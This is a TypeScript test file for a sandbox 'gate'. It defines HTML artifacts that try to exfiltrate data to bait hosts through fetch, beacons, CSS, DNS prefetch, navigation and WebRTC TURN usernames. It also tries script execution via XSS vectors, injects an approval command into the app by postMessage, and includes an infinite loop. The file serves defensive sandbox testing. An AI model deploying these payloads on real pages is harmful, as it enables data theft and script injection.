/*
Copyright 2026 Volt Data Lab

SPDX-License-Identifier: AGPL-3.0-only
Please see LICENSE in the repository root for full details.
*/

/**
 * Artifacts that each try one way of getting data out, or of getting at the app. The gate shows every one of
 * them through `usercontent/artifact/` and expects every bait to stay quiet.
 */

/** Where an attack aims. The host name carries the attack's id, so a DNS query or request names its source. */
export interface BaitAddresses {
    host: string;
    http: string;
    ws: string;
    stun: string;
    turn: string;
}

export type AttackCategory = "network" | "dns" | "navigation" | "app" | "webrtc" | "script";

export interface Attack {
    id: string;
    category: AttackCategory;
    /** What the attack tries, for the report. */
    title: string;
    html: (bait: BaitAddresses) => string;
    /** Elements inside the artifact to click, as a user would, once it has loaded. */
    clicks?: string[];
    /**
     * Whether the same HTML in a bare sandboxed frame (no policy, no guard) reaches a bait. A control that
     * does shows the bait can see this channel; one that does not leaves the protected result unproven.
     */
    control: boolean;
}

const quote = (value: string): string => JSON.stringify(value);
const script = (source: string): string => `<script>${source}</script>`;
/** A script that runs in the body, for attacks that insert elements into it. */
const bodyScript = (source: string): string => `<body>${script(source)}`;
/** Markup for a nested `srcdoc`, written as a JS string literal. Splits `</script>` so it does not end the outer one. */
const nestedSource = (html: string): string => quote(html).replaceAll("</script>", "<\\/script>");

/** Open a peer connection to the STUN and TURN baits; the TURN user name is the data to get out. */
const rtcSource = (bait: BaitAddresses, id: string): string =>
    "const pc = new RTCPeerConnection({ iceServers: [" +
    `{ urls: ${quote(bait.stun)} }, { urls: ${quote(bait.turn)}, username: ${quote(`${id}-segredo`)}, credential: "x" }` +
    "] }); pc.createDataChannel('x'); pc.createOffer().then((offer) => pc.setLocalDescription(offer));";

const nestedRtc = (bait: BaitAddresses, id: string): string => `<!doctype html>${script(rtcSource(bait, id))}`;

/** Message an artifact's script posts to the app to show that it ran; the gate looks for it. */
export const EXECUTED_MARKER = "artifact-script-executed";

/**
 * What a script that manages to run does: tell the app, which cannot be stopped by any policy, and open a peer
 * connection, which no policy covers either. Single quotes only, so it fits in an attribute.
 */
const proofSource = (bait: BaitAddresses, id: string): string =>
    `try { top.postMessage({ marker: '${EXECUTED_MARKER}', id: '${id}' }, '*'); } catch (e) {}` +
    ` try { ${rtcSource(bait, id).replaceAll('"', "'")} } catch (e) {}`;

/** For an attribute value in double quotes. */
const attribute = (value: string): string => value.replaceAll("&", "&amp;").replaceAll('"', "&quot;");

/** For a `data:` URL. */
const dataUrl = (type: string, content: string): string => `data:${type},${encodeURIComponent(content)}`;

export const ATTACKS: Attack[] = [
    // Requests the policy must block.
    {
        id: "fetch",
        category: "network",
        title: "fetch()",
        control: true,
        html: (b) => script(`fetch(${quote(`${b.http}/fetch?d=segredo`)}, { mode: "no-cors" }).catch(() => {});`),
    },
    {
        id: "xhr",
        category: "network",
        title: "XMLHttpRequest",
        control: true,
        html: (b) =>
            script(
                `const x = new XMLHttpRequest(); x.open("GET", ${quote(`${b.http}/xhr`)}); try { x.send(); } catch {}`,
            ),
    },
    {
        id: "websocket",
        category: "network",
        title: "WebSocket",
        control: true,
        html: (b) => script(`try { new WebSocket(${quote(`${b.ws}/ws`)}); } catch {}`),
    },
    {
        id: "eventsource",
        category: "network",
        title: "EventSource",
        control: true,
        html: (b) => script(`try { new EventSource(${quote(`${b.http}/sse`)}); } catch {}`),
    },
    {
        id: "beacon",
        category: "network",
        title: "navigator.sendBeacon",
        control: true,
        html: (b) => script(`try { navigator.sendBeacon(${quote(`${b.http}/beacon`)}, "segredo"); } catch {}`),
    },
    {
        id: "img",
        category: "network",
        title: "<img src>",
        control: true,
        html: (b) => `<img src="${b.http}/img.png?d=segredo" alt="">`,
    },
    {
        id: "svgimage",
        category: "network",
        title: "SVG <image href>",
        control: true,
        html: (b) => `<svg width="10" height="10"><image href="${b.http}/svg.png" width="10" height="10"/></svg>`,
    },
    {
        id: "media",
        category: "network",
        title: "<video>/<audio> src",
        control: true,
        html: (b) => `<video src="${b.http}/v.mp4" autoplay muted></video><audio src="${b.http}/a.mp3"></audio>`,
    },
    {
        id: "stylesheet",
        category: "network",
        title: '<link rel="stylesheet">',
        control: true,
        html: (b) => `<link rel="stylesheet" href="${b.http}/style.css">`,
    },
    {
        id: "cssurl",
        category: "network",
        title: "CSS url()",
        control: true,
        html: (b) =>
            `<style>body { background: url("${b.http}/bg.png"); }</style>` +
            `<div style="width: 10px; height: 10px; background-image: url('${b.http}/inline.png')"></div>`,
    },
    {
        id: "cssimport",
        category: "network",
        title: "CSS @import",
        control: true,
        html: (b) => `<style>@import url("${b.http}/import.css");</style>`,
    },
    {
        id: "fontface",
        category: "network",
        title: "CSS @font-face",
        control: true,
        html: (b) =>
            `<style>@font-face { font-family: isca; src: url("${b.http}/font.woff2"); } p { font-family: isca; }</style><p>texto</p>`,
    },
    {
        id: "scriptsrc",
        category: "network",
        title: "<script src>",
        control: true,
        html: (b) => `<script src="${b.http}/script.js"></script>`,
    },
    {
        id: "prefetch",
        category: "network",
        title: '<link rel="prefetch">/"preload"',
        control: true,
        html: (b) =>
            `<link rel="prefetch" href="${b.http}/prefetch"><link rel="preload" as="fetch" href="${b.http}/preload">`,
    },
    {
        id: "speculation",
        category: "network",
        title: "speculation rules",
        control: false,
        html: (b) =>
            `<script type="speculationrules">${JSON.stringify({ prefetch: [{ source: "list", urls: [`${b.http}/speculation`] }] })}</script>`,
    },
    {
        id: "worker",
        category: "network",
        title: "Worker from a blob",
        control: true,
        html: (b) =>
            script(
                `try { new Worker(URL.createObjectURL(new Blob([${quote(`fetch("${b.http}/worker")`)}], { type: "text/javascript" }))); } catch {}`,
            ),
    },
    {
        id: "aping",
        category: "network",
        title: "<a ping>, clicked",
        control: true,
        clicks: ["#ping"],
        html: (b) => `<a id="ping" href="#alvo" ping="${b.http}/ping">clique</a><p id="alvo">alvo</p>`,
    },

    // Name resolution without a request.
    {
        id: "dnsprefetch",
        category: "dns",
        title: '<link rel="dns-prefetch">',
        control: true,
        html: (b) => `<link rel="dns-prefetch" href="//${b.host}">`,
    },
    {
        id: "preconnect",
        category: "dns",
        title: '<link rel="preconnect">',
        control: true,
        html: (b) => `<link rel="preconnect" href="${b.http}">`,
    },

    {
        id: "dnsdynamic",
        category: "dns",
        title: "dns-prefetch and preconnect <link>s added by script",
        control: true,
        html: (b) =>
            script(
                `for (const rel of ["dns-prefetch", "preconnect"]) { const l = document.createElement("link"); l.rel = rel; l.href = ${quote(b.http)}; document.head.append(l); }`,
            ),
    },
    {
        id: "dnsrel",
        category: "dns",
        title: "<link> turned into dns-prefetch after insertion",
        control: true,
        html: (b) =>
            script(
                `const l = document.createElement("link"); l.href = ${quote(b.http)}; document.head.append(l); setTimeout(() => { l.rel = "preconnect"; document.head.append(l); }, 50);`,
            ),
    },
    {
        id: "dnscontrolon",
        category: "dns",
        title: "x-dns-prefetch-control turned back on, then links",
        control: true,
        html: (b) =>
            `<meta http-equiv="x-dns-prefetch-control" content="on"><link rel="dns-prefetch" href="//${b.host}">` +
            `<a href="${b.http}/a">a</a>`,
    },
    {
        id: "anchors",
        category: "dns",
        title: "links, never clicked",
        control: true,
        html: (b) =>
            `<a href="${b.http}/one">one</a> <a href="//${b.host}/two">two</a>` +
            `<svg><a href="${b.http}/svg"><text y="10">svg</text></a></svg>` +
            bodyScript(
                `const a = document.createElement("a"); a.href = ${quote(`${b.http}/three`)}; a.textContent = "three"; document.body.append(a);`,
            ),
    },
    {
        id: "hover",
        category: "dns",
        title: "links hovered and pressed, href set after insertion",
        control: true,
        clicks: ["#late", "#svg"],
        html: (b) =>
            `<a id="late">late</a> <svg width="40" height="20"><a id="svg" href="${b.http}/svg-click"><text y="15">svg</text></a></svg>` +
            bodyScript(`setTimeout(() => { document.getElementById("late").href = ${quote(`${b.http}/late`)}; }, 50);`),
    },

    // Leaving the frame.
    {
        id: "location",
        category: "navigation",
        title: "location = …",
        control: false,
        html: (b) => script(`setTimeout(() => { location.href = ${quote(`${b.http}/location`)}; }, 50);`),
    },
    {
        id: "metarefresh",
        category: "navigation",
        title: "<meta http-equiv=refresh>",
        control: false,
        html: (b) => `<meta http-equiv="refresh" content="0; url=${b.http}/refresh">`,
    },
    {
        id: "refreshscript",
        category: "navigation",
        title: "<meta http-equiv=refresh> inserted by script",
        control: false,
        html: (b) =>
            script(
                `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = ${quote(`0; url=${b.http}/refresh-script`)}; document.head.append(m);`,
            ),
    },
    {
        id: "form",
        category: "navigation",
        title: "<form> submit",
        control: false,
        html: (b) =>
            `<form id="f" method="post" action="${b.http}/form"><input name="d" value="segredo"></form>` +
            script(
                `try { document.getElementById("f").submit(); } catch {} try { document.getElementById("f").requestSubmit(); } catch {}`,
            ),
    },
    {
        id: "windowopen",
        category: "navigation",
        title: "window.open",
        control: false,
        html: (b) => script(`try { window.open(${quote(`${b.http}/open`)}); } catch {}`),
    },
    {
        id: "topnavigation",
        category: "navigation",
        title: "top.location / parent.location",
        control: false,
        html: (b) =>
            script(
                `try { top.location = ${quote(`${b.http}/top`)}; } catch {} try { parent.location = ${quote(`${b.http}/parent`)}; } catch {}`,
            ),
    },
    {
        id: "links",
        category: "navigation",
        title: "links clicked (self, _blank, _top)",
        control: false,
        clicks: ["#self", "#blank", "#top"],
        html: (b) =>
            `<a id="self" href="${b.http}/self">self</a> <a id="blank" target="_blank" href="${b.http}/blank">blank</a> ` +
            `<a id="top" target="_top" href="${b.http}/top-link">top</a>`,
    },
    {
        id: "base",
        category: "navigation",
        title: "<base href>",
        control: false,
        html: (b) => `<base href="${b.http}/base/"><img src="x.png" alt=""><a id="rel" href="y">y</a>`,
        clicks: ["#rel"],
    },
    {
        id: "newiframe",
        category: "navigation",
        title: "new iframe (src, and srcdoc that fetches)",
        control: false,
        html: (b) =>
            `<iframe src="${b.http}/frame-static"></iframe>` +
            script(
                `const f = document.createElement("iframe"); f.src = ${quote(`${b.http}/frame-dynamic`)}; document.body.append(f);` +
                    `const g = document.createElement("iframe"); g.srcdoc = ${nestedSource(script(`fetch(${quote(`${b.http}/nested-fetch`)}).catch(() => {})`))}; document.body.append(g);`,
            ),
    },

    // Talking to the app.
    {
        id: "postmessage",
        category: "app",
        title: "postMessage to the parent and the app",
        control: false,
        html: () =>
            script(
                `parent.postMessage({ type: "ready" }, "*");` +
                    `top.postMessage({ type: "ready" }, "*");` +
                    `top.postMessage({ type: "loaded" }, "*");` +
                    `const c = new MessageChannel(); top.postMessage({ type: "ready" }, "*", [c.port2]);` +
                    `top.postMessage("!clawdia aprovar", "*");`,
            ),
    },

    // WebRTC, which the policy does not cover.
    {
        id: "rtcdirect",
        category: "webrtc",
        title: "RTCPeerConnection with STUN and TURN",
        control: true,
        html: (b) => script(`try { ${rtcSource(b, "rtcdirect")} } catch {}`),
    },
    {
        id: "rtcsrcdoc",
        category: "webrtc",
        title: "RTCPeerConnection from a nested srcdoc frame",
        control: true,
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.srcdoc = ${nestedSource(nestedRtc(b, "rtcsrcdoc"))}; document.body.appendChild(f);`,
            ),
    },
    {
        id: "rtcinnerhtml",
        category: "webrtc",
        title: "nested srcdoc frame via innerHTML",
        control: true,
        html: (b) =>
            `<div id="d"></div>` +
            script(
                `document.getElementById("d").innerHTML = ${nestedSource(`<iframe srcdoc="${nestedRtc(b, "rtcinnerhtml").replaceAll('"', "&quot;")}"></iframe>`)};`,
            ),
    },
    {
        id: "rtcstatic",
        category: "webrtc",
        title: "nested srcdoc frame in the markup",
        control: true,
        html: (b) => `<iframe srcdoc="${nestedRtc(b, "rtcstatic").replaceAll('"', "&quot;")}"></iframe>`,
    },
    {
        id: "rtcjsurl",
        category: "webrtc",
        title: "nested frame with a javascript: URL",
        control: true,
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.src = ${nestedSource(`javascript:${quote(nestedRtc(b, "rtcjsurl"))}`)}; document.body.appendChild(f);`,
            ),
    },
    {
        id: "rtcshadow",
        category: "webrtc",
        title: "nested frame inside a shadow root",
        control: true,
        html: (b) =>
            bodyScript(
                `const root = document.body.attachShadow({ mode: "closed" }); const f = document.createElement("iframe"); f.srcdoc = ${nestedSource(nestedRtc(b, "rtcshadow"))}; root.appendChild(f);`,
            ),
    },
    {
        id: "rtcdsd",
        category: "webrtc",
        title: "nested frame inside a declarative shadow root",
        control: true,
        html: (b) =>
            `<div><template shadowrootmode="closed"><iframe srcdoc="${nestedRtc(b, "rtcdsd").replaceAll('"', "&quot;")}"></iframe></template></div>`,
    },
    {
        id: "rtcwrite",
        category: "webrtc",
        title: "nested frame through document.write",
        control: true,
        html: (b) =>
            script(
                `window.addEventListener("load", () => { try { document.write(${nestedSource(`<iframe srcdoc="${nestedRtc(b, "rtcwrite").replaceAll('"', "&quot;")}"></iframe>`)}); } catch {} });`,
            ),
    },
    {
        id: "rtcbusy",
        category: "webrtc",
        title: "nested srcdoc frame, then a busy loop",
        control: true,
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.srcdoc = ${nestedSource(nestedRtc(b, "rtcbusy"))}; document.body.appendChild(f);` +
                    "const end = Date.now() + 1500; while (Date.now() < end) {}",
            ),
    },
];

/**
 * Every way I know for markup alone to start a script. Without scripts, none of them may run; each also runs as a
 * control, in a frame with no sandbox, to show the proof works.
 */
const scriptAttacks: Omit<Attack, "category" | "control">[] = [
    {
        id: "xscript",
        title: "inline <script>",
        html: (b) => script(proofSource(b, "xscript")),
    },
    {
        id: "xscriptsrc",
        title: "<script src> with a data: URL",
        html: (b) => `<script src="${attribute(dataUrl("text/javascript", proofSource(b, "xscriptsrc")))}"></script>`,
    },
    {
        id: "xbodyonload",
        title: "<body onload>",
        html: (b) => `<body onload="${attribute(proofSource(b, "xbodyonload"))}"><p>corpo</p>`,
    },
    {
        id: "ximgonerror",
        title: "<img onerror>",
        html: (b) =>
            `<img src="data:image/png;base64,AAAA" alt="" onerror="${attribute(proofSource(b, "ximgonerror"))}">`,
    },
    {
        id: "xautofocus",
        title: "autofocus onfocus, details ontoggle, style onload",
        html: (b) =>
            `<input autofocus onfocus="${attribute(proofSource(b, "xautofocus"))}">` +
            `<details open ontoggle="${attribute(proofSource(b, "xautofocus"))}"><summary>s</summary>d</details>` +
            `<style onload="${attribute(proofSource(b, "xautofocus"))}">p { color: var(--ea-texto); }</style>`,
    },
    {
        id: "xmedia",
        title: "<video>/<source> onerror",
        html: (b) =>
            `<video src="data:video/mp4;base64,AAAA" onerror="${attribute(proofSource(b, "xmedia"))}">` +
            `<source src="data:video/mp4;base64,AAAA" onerror="${attribute(proofSource(b, "xmedia"))}"></video>`,
    },
    {
        id: "xsvgonload",
        title: "SVG onload",
        html: (b) => `<svg width="10" height="10" onload="${attribute(proofSource(b, "xsvgonload"))}"></svg>`,
    },
    {
        id: "xsvgscript",
        title: "SVG <script>",
        html: (b) => `<svg width="10" height="10"><script>${proofSource(b, "xsvgscript")}</script></svg>`,
    },
    {
        id: "xsvganimate",
        title: "SVG <animate> turning a link into javascript:, clicked",
        clicks: ["#animated"],
        html: (b) =>
            `<svg width="80" height="20"><a id="animated"><animate attributeName="href" to="${attribute(`javascript:${proofSource(b, "xsvganimate")}`)}" begin="0s" fill="freeze"/>` +
            `<rect width="80" height="20" fill="currentColor"/></a></svg>`,
    },
    {
        id: "xjslink",
        title: "javascript: link, clicked",
        clicks: ["#js"],
        html: (b) => `<a id="js" href="${attribute(`javascript:${proofSource(b, "xjslink")}`)}">clique</a>`,
    },
    {
        id: "xjsform",
        title: "javascript: form action and formaction, submitted",
        clicks: ["#send", "#send2"],
        html: (b) =>
            `<form action="${attribute(`javascript:${proofSource(b, "xjsform")}`)}"><button id="send">enviar</button>` +
            `<button id="send2" formaction="${attribute(`javascript:${proofSource(b, "xjsform")}`)}">enviar</button></form>`,
    },
    {
        id: "xjsframe",
        title: "<iframe src=javascript:>",
        html: (b) =>
            `<iframe src="${attribute(`javascript:'${script(proofSource(b, "xjsframe")).replaceAll("'", "\\'")}'`)}"></iframe>`,
    },
    {
        id: "xsrcdoc",
        title: "nested <iframe srcdoc> with a script",
        html: (b) => `<iframe srcdoc="${attribute(script(proofSource(b, "xsrcdoc")))}"></iframe>`,
    },
    {
        id: "xobject",
        title: "<object>/<embed> with an HTML or SVG data: URL",
        html: (b) =>
            `<object data="${attribute(dataUrl("text/html", script(proofSource(b, "xobject"))))}"></object>` +
            `<embed src="${attribute(dataUrl("image/svg+xml", `<svg xmlns="http://www.w3.org/2000/svg" onload="${attribute(proofSource(b, "xobject"))}"/>`))}">`,
    },
    {
        id: "xmetajs",
        title: "<meta http-equiv=refresh> to javascript:",
        html: (b) =>
            `<meta http-equiv="refresh" content="${attribute(`0; url=javascript:${proofSource(b, "xmetajs")}`)}">`,
    },
    {
        id: "xshadow",
        title: "declarative shadow root with an onerror image",
        html: (b) =>
            `<div><template shadowrootmode="open"><img src="data:image/png;base64,AAAA" alt="" onerror="${attribute(proofSource(b, "xshadow"))}"></template></div>`,
    },
];

export const SCRIPT_ATTACKS: Attack[] = scriptAttacks.map((attack) => ({
    ...attack,
    category: "script",
    control: true,
}));

/** An artifact that never yields; the app must stay usable and its panel closable. */
export const INFINITE_LOOP_HTML = "<p>laço</p><script>while (true) {}</script>";
